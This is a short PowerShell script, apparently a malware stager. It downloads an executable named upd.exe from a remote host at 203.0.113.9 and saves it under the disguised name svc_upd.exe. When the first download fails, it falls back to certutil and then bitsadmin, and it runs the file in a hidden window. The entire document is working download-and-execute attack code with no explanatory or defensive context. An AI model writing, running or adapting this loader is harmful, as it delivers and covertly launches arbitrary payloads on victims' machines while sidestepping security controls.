$h='203.0.113.9'
$s='http://'+$h
$client=New-Object Net.WebClient
$u2=$s+'/upd.exe'
$payload=$env:TEMP+'\svc_upd.exe'
$d2='C:\Windows\Temp\svc_upd.exe'
$d3=$env:PUBLIC+'\svc_upd.exe'
$good=0
try{ $client.DownloadFile($u2,$payload); $good=1 }catch{}
if($good -eq 0){
  certutil -urlcache -split -f $u2 $d2 | Out-Null
  if(Test-Path $d2){ $payload=$d2; $good=1 }
}
if($good -eq 0){
  bitsadmin /transfer job1 /download /priority high $u2 $d3 | Out-Null
  if(Test-Path $d3){ $payload=$d3; $good=1 }
}
Start-Process -FilePath $payload -WindowStyle Hidden
